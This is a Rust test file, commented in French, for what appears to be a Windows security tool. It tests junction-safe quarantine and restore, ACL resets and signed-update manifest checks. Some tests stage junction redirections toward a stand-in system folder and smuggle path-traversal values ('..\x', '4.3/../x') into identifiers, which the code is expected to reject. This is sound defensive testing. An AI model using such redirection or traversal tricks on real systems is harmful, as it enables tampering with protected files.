/// Audit du 2026-11-23, A-8-1 : plus de priorité basse pour tout le processus ; fils lourds et périodiques en arrière-plan,
/// fil des 4663 des leurres et fil du canal de commandes au-dessus de la normale, par une seule fonction
#[test]
fn a8_1_priorites_des_fils() {
    let main = include_str!("main.rs");
    assert!(!main.contains("priorite_basse") && !main.contains("BELOW_NORMAL") && !main.contains("SetPriorityClass"), "processus en priorité normale");
    for (f, src) in [("moniteur.rs", include_str!("moniteur.rs")), ("canal.rs", include_str!("canal.rs")), ("vol_donnees.rs", include_str!("vol_donnees.rs")),
                     ("hygiene.rs", include_str!("hygiene.rs")), ("evenements.rs", include_str!("evenements.rs"))] {
        assert!(!src.contains("SetThreadPriority") && !src.contains("SetPriorityClass") && !src.contains("BELOW_NORMAL"), "{f} : priorité réglée hors de natif::fil_priorite");
    }
    // Fil nommé : l'appel suit sa création, avant toute autre ligne de travail
    let fil = |src: &str, nom: &str, attendu: &str| {
        let src = src.replace("\r\n", "\n");
        let i = src.find(&format!(".name(\"{nom}\".into()).spawn(")).unwrap_or_else(|| panic!("fil {nom} introuvable"));
        let corps = src[i..].lines().take(3).collect::<Vec<_>>().join("\n");
        assert!(corps.contains(attendu), "fil {nom} : {attendu} attendu en tête\n{corps}");
    };
    let m = include_str!("moniteur.rs");
    for nom in ["persistance", "contrôles", "listes de menaces"] {
        fil(m, nom, "natif::fil_priorite(natif::Priorite::Arriere)");
    }
    fil(include_str!("vol_donnees.rs"), "audit données sensibles", "natif::fil_priorite(crate::natif::Priorite::Arriere)");
    fil(include_str!("canal.rs"), "commandes", "natif::fil_priorite(crate::natif::Priorite::Haute)");
    let v = include_str!("vol_donnees.rs");
    assert!(v.contains("evenements::abonner_avec_priorite(\"Security\", \"*[System[EventID=4663]]\", crate::collectes::Collecte::JournalSecurite, Some(crate::natif::Priorite::Haute),"),
            "fil des 4663 des leurres au-dessus de la normale");
    let e = include_str!("evenements.rs").replace("\r\n", "\n");
    let a = &e[e.find("pub fn abonner_avec_priorite(").unwrap()..];
    let a = &a[a.find(".spawn(move ||").unwrap()..];
    assert!(a[..300].contains("crate::natif::fil_priorite(p)"), "priorité posée au début du fil d'abonnement");
    // Surveillance (cycle de 3 s) : jamais en arrière-plan
    let s = m.replace("\r\n", "\n");
    let s = &s[s.find(".name(\"surveillance\".into())").unwrap()..];
    assert!(!s[..s.find("}).unwrap();").unwrap()].contains("fil_priorite"), "cycle de surveillance laissé en priorité normale");
}

fn contenu_dossier(d: &std::path::Path) -> Vec<String> {
    let mut v: Vec<String> = std::fs::read_dir(d).map(|l| l.flatten().map(|e| e.file_name().to_string_lossy().to_string()).collect()).unwrap_or_default();
    v.sort();
    v
}

#[test]
fn lot1ter_meme_chemin_et_chemin_final() {
    use crate::natif::{chemin_final, forme_longue, meme_chemin, ouvrir_verifie, ErreurOuverture};
    assert!(meme_chemin(r"\\?\C:\Users\Marie\x.txt", r"c:\users\marie\X.TXT"));
    assert!(meme_chemin(r"\\?\UNC\serveur\partage\x", r"\\serveur\partage\x\"));
    assert!(meme_chemin("C:/a/b", r"C:\a\b"));
    assert!(!meme_chemin(r"C:\a\b", r"C:\a\bc"));
    assert!(!meme_chemin("", ""));
    assert!(!meme_chemin(r"\\?\C:\Windows\System32\x", r"C:\Users\x"));
    let d = dossier_test("chemin-final");
    let f = d.join("a.txt");
    std::fs::write(&f, b"a").unwrap();
    let h = ouvrir_verifie(&f, 0x8000_0000 | 0x0010_0000, 0x7, false).unwrap();
    // Le dossier temporaire peut lui-même être désigné en noms courts (CI) : comparaison avec la forme longue
    assert!(meme_chemin(&chemin_final(&h).unwrap(), &forme_longue(&f).to_string_lossy()));
    assert_eq!(ouvrir_verifie(&d.join("absent.txt"), 0x8000_0000, 0x7, false).unwrap_err(), ErreurOuverture::Absent);
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1ter_jonction_avant_restauration() {
    use crate::reponse::{creer_sans_lien, quarantaine_transaction};
    let d = dossier_test("jonction-restauration");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    let origine = d.join("Documents");
    let systeme = d.join("systeme"); // tient lieu de dossier système
    std::fs::create_dir_all(&origine).unwrap();
    std::fs::create_dir_all(&systeme).unwrap();
    let f = origine.join("pilote.dll");
    std::fs::write(&f, b"contenu").unwrap();
    let m = Manifeste::new(&d, 0);
    let mut liste = Vec::new();
    quarantaine_transaction(&dq, &mut liste, &f, "j1", "test", &sddl, &|l| m.ecrire(l)).unwrap();
    // Avant la restauration, Documents est remplacé par une jonction vers le dossier « système »
    std::fs::remove_dir(&origine).unwrap();
    jonction(&origine, &systeme);
    let r = restaurer_test(&dq, &mut liste, "j1", &|l| m.ecrire(l));
    assert!(r.unwrap_err().contains("lien"), "restauration refusée");
    assert!(contenu_dossier(&systeme).is_empty(), "rien d'écrit hors du dossier d'origine");
    assert_eq!(liste.len(), 1, "copie et entrée intactes");
    // Même sans le contrôle préalable (jonction posée juste après lui) : création détournée détectée par le
    // chemin final, fichier créé supprimé par son handle
    assert!(crate::natif::creer_verifie(&f).is_err());
    assert!(contenu_dossier(&systeme).is_empty(), "fichier détourné retiré");
    assert!(creer_sans_lien(&f).is_err());
    std::fs::remove_dir(&origine).unwrap(); // retire la jonction, pas sa cible
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1ter_jonction_pendant_la_quarantaine() {
    use crate::reponse::quarantaine_transaction;
    let d = dossier_test("jonction-quarantaine");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    let telechargements = d.join("Telechargements");
    let systeme = d.join("systeme");
    std::fs::create_dir_all(&systeme).unwrap();
    std::fs::write(systeme.join("setup.exe"), b"fichier systeme").unwrap();
    // Entre le contrôle (chemin demandé dans Téléchargements) et l'opération, le dossier devient une jonction
    jonction(&telechargements, &systeme);
    let m = Manifeste::new(&d, 0);
    let mut liste = Vec::new();
    let r = quarantaine_transaction(&dq, &mut liste, &telechargements.join("setup.exe"), "q1", "test", &sddl, &|l| m.ecrire(l));
    assert!(r.unwrap_err().contains("ailleurs"), "chemin final différent : refus");
    assert_eq!(std::fs::read(systeme.join("setup.exe")).unwrap(), b"fichier systeme", "rien de supprimé");
    assert!(contenu_dossier(&dq).is_empty() && liste.is_empty(), "rien de lu ni de copié");
    // Le dernier élément lui-même est une jonction : refus aussi
    let r = quarantaine_transaction(&dq, &mut liste, &telechargements, "q2", "test", &sddl, &|l| m.ecrire(l));
    assert!(r.is_err());
    std::fs::remove_dir(&telechargements).unwrap();
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1ter_lien_dans_le_chemin_au_demarrage() {
    use crate::reponse::{etat_original, Original};
    let d = dossier_test("jonction-reprise");
    let systeme = d.join("systeme");
    std::fs::create_dir_all(&systeme).unwrap();
    std::fs::write(systeme.join("x.txt"), b"meme contenu").unwrap();
    let sha = crate::hygiene::empreinte_fichier(&systeme.join("x.txt")).unwrap();
    assert_eq!(etat_original(&systeme.join("x.txt"), &sha), Original::Identique);
    // Même contenu, mais atteint par une jonction : « différent », la copie sera gardée
    let lien = d.join("lien");
    jonction(&lien, &systeme);
    assert_eq!(etat_original(&lien.join("x.txt"), &sha), Original::Different);
    assert_eq!(etat_original(&lien, &sha), Original::Different, "le chemin est lui-même un lien");
    assert_eq!(etat_original(&d.join("absent.txt"), &sha), Original::Absent);
    std::fs::remove_dir(&lien).unwrap();
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1ter_restauration_sans_session_jamais_en_system() {
    use crate::reponse::{cible_restauration, CibleRestauration};
    let utilisateur = "S-1-5-21-1-2-3-1001";
    assert_eq!(cible_restauration(Some(utilisateur), true), CibleRestauration::Origine);
    assert!(matches!(cible_restauration(Some(utilisateur), false), CibleRestauration::Repli(_)), "pas de session : repli");
    for systeme in ["S-1-5-18", "S-1-5-32-544", "S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464"] {
        assert!(matches!(cible_restauration(Some(systeme), true), CibleRestauration::Repli(_)), "{systeme}");
    }
    assert!(matches!(cible_restauration(None, true), CibleRestauration::Repli(_)));
    // Emprunt du jeton d'un compte sans session : erreur, et l'opération n'est pas exécutée
    let mut execute = false;
    assert!(crate::natif::avec_jeton_de(utilisateur, || execute = true).is_err());
    assert!(!execute);
}


/// Forme courte (8.3) d'un chemin existant, si le volume en crée
fn forme_courte(p: &std::path::Path) -> Option<std::path::PathBuf> {
    use windows::core::PCWSTR;
    use windows::Win32::Storage::FileSystem::GetShortPathNameW;
    let n: Vec<u16> = p.to_string_lossy().encode_utf16().chain(Some(0)).collect();
    let mut t = vec![0u16; 1024];
    let l = unsafe { GetShortPathNameW(PCWSTR(n.as_ptr()), Some(&mut t)) } as usize;
    (l > 0 && l < t.len()).then(|| std::path::PathBuf::from(String::from_utf16_lossy(&t[..l])))
}

#[test]
fn lot1ter_chemin_en_noms_courts_accepte() {
    // CI : le dossier temporaire est atteint par un nom court (C:\Users\RUNNER~1\…) alors que Windows rend le
    // chemin final en noms longs ; un chemin légitime ne doit pas être pris pour un détournement
    use crate::natif::{creer_verifie, forme_longue, meme_chemin, ouvrir_verifie};
    use crate::reponse::{etat_original, Original};
    let d = dossier_test("noms-courts");
    let long = d.join("un dossier au nom vraiment long");
    std::fs::create_dir_all(&long).unwrap();
    let f = long.join("fichier au nom tres long.txt");
    std::fs::write(&f, b"contenu").unwrap();
    let sha = crate::hygiene::empreinte_fichier(&f).unwrap();
    // Le dossier temporaire peut lui-même être désigné en noms courts (CI) : références en forme longue
    let f_long = forme_longue(&f);
    assert!(!f_long.to_string_lossy().contains('~'), "{}", f_long.display());
    match forme_courte(&f).filter(|c| !meme_chemin(&c.to_string_lossy(), &f_long.to_string_lossy())) {
        Some(court) => {
            assert!(meme_chemin(&forme_longue(&court).to_string_lossy(), &f_long.to_string_lossy()), "{}", court.display());
            assert!(ouvrir_verifie(&court, 0x8000_0000 | 0x0010_0000, 0x7, false).is_ok(), "{}", court.display());
            assert_eq!(etat_original(&court, &sha), Original::Identique);
            // Fichier à créer dans un dossier désigné par son nom court
            let dossier_court = forme_courte(&long).unwrap();
            let nouveau = dossier_court.join("nouveau.txt");
            assert!(creer_verifie(&nouveau).is_ok(), "{}", nouveau.display());
            assert!(long.join("nouveau.txt").exists());
        }
        None => eprintln!("noms courts 8.3 désactivés sur ce volume : cas de la CI non reproductible ici"),
    }
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ lot 1 ter, revue de la PR 5

#[test]
fn lot1ter_reinitialisation_garde_les_droits_poses_a_la_creation() {
    use crate::natif::{copier_protege, creer_dossier_protege, lire_securite};
    use crate::protection::{icacls, proprietaire_acceptable, reinitialiser_contenu};
    let d = dossier_test("reinitialisation");
    let (moi, _) = sddl_test(&d);
    // Racine : droit de lecture hérité pour Utilisateurs (tient lieu des comptes autorisés)
    assert!(icacls(&[&d.to_string_lossy(), "/grant", "*S-1-5-32-545:(OI)(CI)RX"]));
    let q = d.join("quarantaine");
    std::fs::create_dir_all(&q).unwrap();
    let source = d.join("source.bin");
    std::fs::write(&source, b"contenu").unwrap();
    let copie = q.join("x.quarantaine");
    copier_protege(&source, &copie, &format!("O:{moi}D:P(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;{moi})")).unwrap();
    std::fs::create_dir_all(d.join("restaurations")).unwrap();
    let repli = d.join("restaurations").join("id1");
    assert!(creer_dossier_protege(&repli, &format!("O:{moi}D:P(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;{moi})(A;OICI;0x1200a9;;;S-1-5-32-546)")));
    let ordinaire = d.join("ordinaire.json");
    std::fs::write(&ordinaire, b"{}").unwrap();
    assert!(icacls(&[&ordinaire.to_string_lossy(), "/grant", "*S-1-5-11:F"]));
    // DACL protégée et propriétaire de confiance, mais Utilisateurs authentifiés peut y écrire : pas gardé
    let ecrivable = d.join("protege-mais-ecrivable.json");
    copier_protege(&source, &ecrivable, &format!("O:{moi}D:P(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;{moi})(A;;0x1301bf;;;S-1-5-11)")).unwrap();
    // En service, la règle est « propriétaire SYSTEM ou Administrateurs » ; ici le compte du test en tient lieu
    reinitialiser_contenu(&d, &|o: &str| o == moi || proprietaire_acceptable(o));
    let s = lire_securite(&copie).unwrap();
    assert!(s.protege, "copie de quarantaine : héritage toujours coupé");
    assert!(!s.aces.iter().any(|a| a.sid == "S-1-5-32-545"), "aucun droit hérité ajouté : {:?}", s.aces);
    let s = lire_securite(&repli).unwrap();
    assert!(s.protege && s.aces.iter().any(|a| a.sid == "S-1-5-32-546"), "dossier de repli : lecteur conservé {:?}", s.aces);
    let s = lire_securite(&ordinaire).unwrap();
    assert!(!s.aces.iter().any(|a| a.sid == "S-1-5-11"), "élément ordinaire : entrée explicite retirée {:?}", s.aces);
    assert!(s.aces.iter().any(|a| a.sid == "S-1-5-32-545"), "élément ordinaire : droits hérités du dossier");
    let s = lire_securite(&ecrivable).unwrap();
    assert!(!s.aces.iter().any(|a| a.sid == "S-1-5-11"), "écriture d'un autre compte : réinitialisé {:?}", s.aces);
    assert!(!s.protege && s.aces.iter().any(|a| a.sid == "S-1-5-32-545"));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1ter_dossier_de_repli_verifie() {
    use crate::natif::lire_securite;
    use crate::protection::{droits_conformes_pour, SID_ADMINISTRATEURS as BA, SID_SYSTEME as SY};
    use crate::reponse::preparer_dossier_repli;
    let d = dossier_test("repli");
    let (moi, _) = sddl_test(&d);
    let lecteur = "S-1-5-32-546";
    let sddl = format!("O:{moi}D:P(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;{moi})(A;OICI;0x1200a9;;;{lecteur})");
    let conforme = |s: &crate::natif::Securite| droits_conformes_pour(s, &|o: &str| o == moi, &[SY, BA, moi.as_str()], &[lecteur]);
    let base = d.join("restaurations");
    // Création normale
    let r = preparer_dossier_repli(&base, "a1", &sddl, false, &conforme).unwrap();
    assert!(conforme(&lire_securite(&r).unwrap()).is_ok());
    // Sous-dossier préexistant aux droits incorrects (hérités, sans le lecteur) : droits réimposés puis relus
    std::fs::create_dir_all(base.join("a2")).unwrap();
    assert!(conforme(&lire_securite(&base.join("a2")).unwrap()).is_err());
    let r = preparer_dossier_repli(&base, "a2", &sddl, false, &conforme).unwrap();
    let s = lire_securite(&r).unwrap();
    assert!(s.protege && s.aces.iter().any(|a| a.sid == lecteur), "{:?}", s.aces);
    // Sous-dossier remplacé par une jonction (vers un dossier « système ») : refus
    let systeme = d.join("systeme");
    std::fs::create_dir_all(&systeme).unwrap();
    jonction(&base.join("a3"), &systeme);
    assert!(preparer_dossier_repli(&base, "a3", &sddl, false, &conforme).unwrap_err().contains("lien"));
    std::fs::remove_dir(base.join("a3")).unwrap();
    // Dossier restaurations lui-même remplacé par une jonction : refus
    let base2 = d.join("restaurations2");
    jonction(&base2, &systeme);
    assert!(preparer_dossier_repli(&base2, "a4", &sddl, false, &conforme).is_err());
    assert!(contenu_dossier(&systeme).is_empty(), "rien de créé dans la cible de la jonction");
    std::fs::remove_dir(&base2).unwrap();
    // Protection du dossier de données en échec : refus
    assert!(preparer_dossier_repli(&base, "a5", &sddl, true, &conforme).unwrap_err().contains("échec"));
    assert!(!base.join("a5").exists());
    // Dossier restaurations impossible à créer (parent absent) : erreur, pas ignorée
    assert!(preparer_dossier_repli(&d.join("absent").join("restaurations"), "a6", &sddl, false, &conforme).is_err());
    // Identifiant qui sortirait du dossier : refus
    assert!(preparer_dossier_repli(&base, r"..\x", &sddl, false, &conforme).is_err());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1ter_garder_tel_quel_sans_ecriture_etrangere() {
    use crate::protection::{a_garder_tel_quel, proprietaire_acceptable, SID_ADMINISTRATEURS as BA, SID_SYSTEME as SY};
    let ok = |s: &crate::natif::Securite| a_garder_tel_quel(s, &proprietaire_acceptable);
    let lecteur = "S-1-5-21-1-2-3-1001";
    // Copie de quarantaine, secrets, jeton : SYSTEM et Administrateurs seulement
    assert!(ok(&securite(SY, true, &[(true, 0x1f01ff, SY), (true, 0x1f01ff, BA)])));
    // Dossier de repli : lecteur en lecture seule
    assert!(ok(&securite(SY, true, &[(true, 0x1f01ff, SY), (true, 0x1f01ff, BA), (true, 0x1200a9, lecteur)])));
    // Un autre compte avec un droit d'écriture, quel qu'il soit : réinitialisé
    for ecriture in [0x2u32, 0x4, 0x10, 0x40, 0x100, 0x1_0000, 0x4_0000, 0x8_0000, 0x0200_0000, 0x1000_0000, 0x4000_0000] {
        assert!(!ok(&securite(SY, true, &[(true, 0x1f01ff, SY), (true, 0x1200a9 | ecriture, lecteur)])), "droit {ecriture:#x}");
    }
    assert!(!ok(&securite(SY, true, &[(true, 0x1f01ff, "S-1-1-0")])), "Tout le monde en contrôle total");
    // Un refus explicite ne compte pas comme un droit
    assert!(ok(&securite(SY, true, &[(false, 0x1f01ff, "S-1-1-0"), (true, 0x1f01ff, SY)])));
    // Héritage actif, propriétaire étranger, entrée inconnue : réinitialisé
    assert!(!ok(&securite(SY, false, &[(true, 0x1f01ff, SY)])));
    assert!(!ok(&securite(lecteur, true, &[(true, 0x1f01ff, SY)])));
    let mut inconnue = securite(SY, true, &[(true, 0x1f01ff, SY)]);
    inconnue.ace_inconnue = true;
    assert!(!ok(&inconnue));
}

// ------------------------------------------------------------ lot 2 : mise à jour, version lue dans le paquet signé

fn manifeste_json(version: &str, fichiers: &[(&str, &str, &str)]) -> Vec<u8> {
    let f: Vec<String> = fichiers.iter().map(|(n, u, h)| format!(r#"{{"Nom":"{n}","Url":"{u}","Sha256":"{h}"}}"#)).collect();
    format!(r#"{{"Version":"{version}","Fichiers":[{}]}}"#, f.join(",")).into_bytes()
}

#[test]
fn lot2_manifeste_strict() {
    use crate::maj::lire_manifeste;
    let h = "ab".repeat(32);
    let url = "https://github.com/cryptobones-1337/deR4Tizer/releases/download/v4.4/deR4Tizer.msi";
    let m = lire_manifeste(&manifeste_json("4.4", &[("deR4Tizer.msi", url, &h)])).unwrap();
    assert_eq!(m.version, "4.4");
    let mut bom = "\u{feff}".as_bytes().to_vec();
    bom.extend(manifeste_json("4.4", &[("deR4Tizer.msi", url, &h)]));
    assert!(lire_manifeste(&bom).is_ok(), "BOM UTF-8 accepté");
    let refus = |octets: Vec<u8>, attendu: &str| {
        let e = lire_manifeste(&octets).unwrap_err();
        assert!(e.contains(attendu), "{e}");
    };
    // Fichier manquant, en double, inattendu
    refus(manifeste_json("4.4", &[]), "absent");
    refus(manifeste_json("4.4", &[("deR4Tizer.msi", url, &h), ("deR4Tizer.msi", url, &h)]), "double");
    refus(manifeste_json("4.4", &[("deR4Tizer.msi", url, &h), ("deR4TizerSvc.exe", url, &h)]), "inattendu");
    refus(manifeste_json("4.4", &[("autre.msi", url, &h)]), "inattendu");
    // Champs inconnus ou manquants, version, empreinte, adresse
    refus(br#"{"Version":"4.4","Fichiers":[],"Clef":"x"}"#.to_vec(), "invalide");
    refus(format!(r#"{{"Version":"4.4","Fichiers":[{{"Nom":"deR4Tizer.msi","Url":"{url}","Sha256":"{h}","Taille":1}}]}}"#).into_bytes(), "invalide");
    refus(format!(r#"{{"Version":"4.4","Fichiers":[{{"Nom":"deR4Tizer.msi","Url":"{url}"}}]}}"#).into_bytes(), "invalide");
    refus(manifeste_json("99.0-beta", &[("deR4Tizer.msi", url, &h)]), "version");
    refus(manifeste_json("4..4", &[("deR4Tizer.msi", url, &h)]), "version");
    refus(manifeste_json("4.4", &[("deR4Tizer.msi", url, "abc")]), "empreinte");
    refus(manifeste_json("4.4", &[("deR4Tizer.msi", "http://exemple.invalid/x.msi", &h)]), "adresse");
    refus(manifeste_json("4.4", &[("deR4Tizer.msi", "https://exemple.invalid/a b.msi", &h)]), "adresse");
    // Taille bornée
    let mut gros = manifeste_json("4.4", &[("deR4Tizer.msi", url, &h)]);
    gros.extend(std::iter::repeat_n(b' ', 70_000));
    refus(gros, "trop gros");
    refus(vec![0xff, 0xfe, 0x00], "UTF-8");
    // Mini-fuzz : jamais de panique
    torturer(&manifeste_json("4.4", &[("deR4Tizer.msi", url, &h)]), &mut |d| {
        let _ = lire_manifeste(d);
    });
}

#[test]
fn lot2_decision_installation() {
    use crate::maj::{cles_epinglees, decision_installation, lire_manifeste, meme_version, Artefact, UPGRADE_CODE};
    let h = "ab".repeat(32);
    let cle = "c1".repeat(32);
    let cles = cles_epinglees(Some(&cle));
    let url = "https://github.com/cryptobones-1337/deR4Tizer/releases/download/v4.4/deR4Tizer.msi";
    let m = lire_manifeste(&manifeste_json("4.4", &[("deR4Tizer.msi", url, &h)])).unwrap();
    let bon = Artefact { sha256: h.clone(), cle: Some(cle.clone()), proprietes: Some(("4.4.0".into(), UPGRADE_CODE.into())) };
    assert!(decision_installation(&m, &bon, "4.3", &cles).is_ok());
    assert!(meme_version("4.4", "4.4.0") && !meme_version("4.4", "4.4.1") && !meme_version("4.4", "x"));
    let refus = |a: &Artefact, installee: &str, cles: &[String], attendu: &str| {
        let e = decision_installation(&m, a, installee, cles).unwrap_err();
        assert!(e.contains(attendu), "{e}");
    };
    // Version de l'artefact ≠ manifeste (manifeste « 4.4 » pour un ancien paquet signé)
    refus(&Artefact { proprietes: Some(("4.1.0".into(), UPGRADE_CODE.into())), ..bon.clone() }, "4.3", &cles, "différente");
    // Version égale ou plus ancienne que la version installée
    refus(&bon, "4.4", &cles, "pas plus récente");
    refus(&bon, "4.10", &cles, "pas plus récente");
    // Empreinte fausse
    refus(&Artefact { sha256: "cd".repeat(32), ..bon.clone() }, "4.3", &cles, "empreinte");
    // Signature absente (ou invalide, ou révoquée)
    refus(&Artefact { cle: None, ..bon.clone() }, "4.3", &cles, "signature");
    // Clé inattendue
    refus(&Artefact { cle: Some("ee".repeat(32)), ..bon.clone() }, "4.3", &cles, "autre clé");
    // Liste de clés vide ou mal formée
    refus(&bon, "4.3", &cles_epinglees(None), "épinglée");
    refus(&bon, "4.3", &cles_epinglees(Some("c1c1 ; trop-court ;")), "épinglée");
    // Paquet signé d'un autre produit, propriétés illisibles
    refus(&Artefact { proprietes: Some(("4.4.0".into(), "{00000000-0000-0000-0000-000000000000}".into())), ..bon.clone() }, "4.3", &cles, "autre produit");
    refus(&Artefact { proprietes: None, ..bon.clone() }, "4.3", &cles, "illisibles");
}

#[test]
fn lot2_adresse_du_paquet_de_retour() {
    use crate::maj::url_paquet_version;
    assert_eq!(url_paquet_version("https://github.com/cryptobones-1337/deR4Tizer/releases/latest/download/manifeste.json", "4.3").as_deref(),
        Some("https://github.com/cryptobones-1337/deR4Tizer/releases/download/v4.3/deR4Tizer.msi"));
    assert!(url_paquet_version("http://github.com/x/releases/latest/download/manifeste.json", "4.3").is_none());
    assert!(url_paquet_version("https://exemple.invalid/manifeste.json", "4.3").is_none());
    assert!(url_paquet_version("https://github.com/x/releases/latest/download/autre.json", "4.3").is_none());
    assert!(url_paquet_version("https://github.com/x/releases/latest/download/manifeste.json", "4.3/../x").is_none());
}

/// Audit du 2026-11-23, A-3-2 : un manifeste plus ancien que la version installée n'est plus rapporté « à jour » (un
/// manifeste remplacé par un vieux gelait les mises à jour sans aucun signe) ; égalité : à jour ; plus récent : la
/// vérification du paquet continue
#[test]
fn audit_a32_manifeste_plus_ancien_distinct() {
    use crate::maj::{comparer_versions, statut_comparaison, Comparaison, Issue};
    assert_eq!(comparer_versions("4.2", "4.3"), Comparaison::PlusAncienne);
    assert_eq!(comparer_versions("4.9", "4.10"), Comparaison::PlusAncienne);
    assert_eq!(comparer_versions("4.3", "4.3"), Comparaison::Egale);
    assert_eq!(comparer_versions("4.3.0", "4.3"), Comparaison::Egale);
    assert_eq!(comparer_versions("4.4", "4.3"), Comparaison::PlusRecente);
    let (statut, issue) = statut_comparaison("4.2", "4.3").expect("4.2 sous 4.3 : statut attendu");
    assert_eq!(issue, Issue::ManifesteAncien);
    assert!(statut.starts_with("manifeste plus ancien que la version installée") && statut.contains("manifeste 4.2") && statut.contains("installée 4.3"), "{statut}");
    assert_ne!(statut, "à jour");
    assert_eq!(statut_comparaison("4.3", "4.3"), Some(("à jour".to_string(), Issue::Lu)));
    assert_eq!(statut_comparaison("4.3.0", "4.3"), Some(("à jour".to_string(), Issue::Lu)));
    assert_eq!(statut_comparaison("4.4", "4.3"), None);
}

/// Audit du 2026-11-23, T-12 : après un manifeste non obtenu, nouveaux essais à 15 min puis 1 h (au lieu de 24 h), un 404
/// dit « manifeste introuvable (404) », et une série d'échecs de 24 h ou plus devient « à vérifier » en page Santé
#[test]
fn audit_t12_essais_apres_echec_et_sante() {
    use crate::maj::{code_controle, debut_echecs, delai_avant_controle, texte_echec_manifeste, Issue, ECHEC_PROLONGE_S, PERIODE_S};
    // Calendrier
    assert_eq!(PERIODE_S, 86_400);
    assert_eq!(delai_avant_controle(0), PERIODE_S);
    assert_eq!(delai_avant_controle(1), 900);
    assert_eq!(delai_avant_controle(2), 3_600);
    assert_eq!(delai_avant_controle(3), PERIODE_S);
    assert_eq!(delai_avant_controle(u32::MAX), PERIODE_S);
    // Texte d'un 404 ; les autres erreurs gardent le texte de curl
    assert_eq!(texte_echec_manifeste("curl: (22) The requested URL returned error: 404"), "manifeste introuvable (404)");
    for autre in ["curl: (22) The requested URL returned error: 500", "curl: (22) The requested URL returned error: 4040", "curl: (6) Could not resolve host: github.com", "", "returned error: "] {
        let t = texte_echec_manifeste(autre);
        assert!(t.starts_with("manifeste illisible (") && t.contains(autre), "{autre} : {t}");
    }
    torturer_texte("curl: (22) The requested URL returned error: 404", &mut |t| {
        let _ = texte_echec_manifeste(t);
    });
    // Début de la série d'échecs : gardé tant que les contrôles échouent, effacé au premier manifeste lu
    let t = 1_800_000_000;
    assert_eq!(debut_echecs(Issue::Echec, 0, t), t);
    assert_eq!(debut_echecs(Issue::Echec, t - 100, t), t - 100);
    assert_eq!(debut_echecs(Issue::Echec, t + 100, t), t, "date future : la série repart de maintenant");
    assert_eq!(debut_echecs(Issue::Echec, -5, t), t);
    assert_eq!(debut_echecs(Issue::Lu, t - 100, t), 0);
    assert_eq!(debut_echecs(Issue::ManifesteAncien, t - 100, t), 0);
    // Codes de la page Santé
    assert_eq!(code_controle(Issue::Lu, 0, t), "");
    assert_eq!(code_controle(Issue::ManifesteAncien, 0, t), "ManifesteAncien");
    assert_eq!(code_controle(Issue::Echec, t, t), "EchecRecent");
    assert_eq!(code_controle(Issue::Echec, t - ECHEC_PROLONGE_S + 1, t), "EchecRecent");
    assert_eq!(code_controle(Issue::Echec, t - ECHEC_PROLONGE_S, t), "EchecProlonge");
    // Scénario T-12 rejoué : 404 à t0 et ensuite, sans redémarrage. Contrôles à t0, +15 min, +1 h 15, puis +25 h 15 : ce
    // dernier est le premier à 24 h ou plus, et il dit « EchecProlonge »
    let t0 = t;
    let (mut heure, mut depuis, mut echecs) = (t0, 0i64, 0u32);
    let mut vus = Vec::new();
    for _ in 0..4 {
        depuis = debut_echecs(Issue::Echec, depuis, heure);
        echecs += 1;
        vus.push((heure - t0, code_controle(Issue::Echec, depuis, heure)));
        heure += delai_avant_controle(echecs) as i64;
    }
    assert_eq!(vus, vec![(0, "EchecRecent"), (900, "EchecRecent"), (4_500, "EchecRecent"), (4_500 + 86_400, "EchecProlonge")]);
    // Manifeste de nouveau lu : série close, période normale
    assert_eq!(debut_echecs(Issue::Lu, depuis, heure), 0);
    assert_eq!(delai_avant_controle(0), PERIODE_S);
}

/// Audit de #294, S294-01 : un maj.json mal formé n'était plus jamais réécrit (relu par `lire`, marqué « non chargé »,
/// donc refusé par `ecrire`) : le statut restait figé alors que les contrôles suivants échouaient. Il est réécrit au
/// contrôle suivant ; la série d'échecs repart alors de ce contrôle, puis se poursuit normalement
#[test]
fn s294_01_maj_json_mal_forme_reecrit_au_controle_suivant() {
    use crate::maj::{publier_vers, StatutMaj};
    let controle = |code, auto, echec_precedent| crate::maj::Controle { code, auto, echec_precedent };
    let d = std::env::temp_dir().join(format!("d4t-s294-01-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("maj.json");
    let nom = "essai-s294-01\\maj.json";
    let lire = |f: &std::path::Path| -> serde_json::Value { serde_json::from_str(&std::fs::read_to_string(f).unwrap()).expect("maj.json réécrit en JSON valide") };
    let t = 1_800_000_000i64;
    for mal in ["{\"Statut\":\"à jour\"", "pas du json", "\u{feff}[1,2]", "{\"EchecDepuisS\":\"texte\"}"] {
        std::fs::write(&f, mal).unwrap();
        publier_vers(nom, &f, String::new(), "manifeste introuvable (404)".into(), controle(StatutMaj::ManifesteNonObtenu, false, false), t).expect("maj.json mal formé : réécrit au contrôle suivant");
        let v = lire(&f);
        assert_eq!(v["Statut"], "manifeste introuvable (404)", "{mal}");
        assert_eq!(v["Controle"], "EchecRecent", "{mal}");
        assert_eq!(v["EchecDepuisS"], t, "{mal} : la série repart de ce contrôle");
    }
    // Contrôle suivant, 24 h plus tard : série reprise du fichier réécrit
    publier_vers(nom, &f, String::new(), "manifeste introuvable (404)".into(), controle(StatutMaj::ManifesteNonObtenu, false, false), t + 86_400).unwrap();
    let v = lire(&f);
    assert_eq!((v["EchecDepuisS"].as_i64(), v["Controle"].as_str()), (Some(t), Some("EchecProlonge")));
    // Manifeste de nouveau lu : série close
    publier_vers(nom, &f, "4.3".into(), "à jour".into(), controle(StatutMaj::AJour, false, false), t + 86_500).unwrap();
    let v = lire(&f);
    assert_eq!((v["EchecDepuisS"].as_i64(), v["Controle"].as_str(), v["Statut"].as_str()), (Some(0), Some(""), Some("à jour")));
    let _ = std::fs::remove_dir_all(&d);
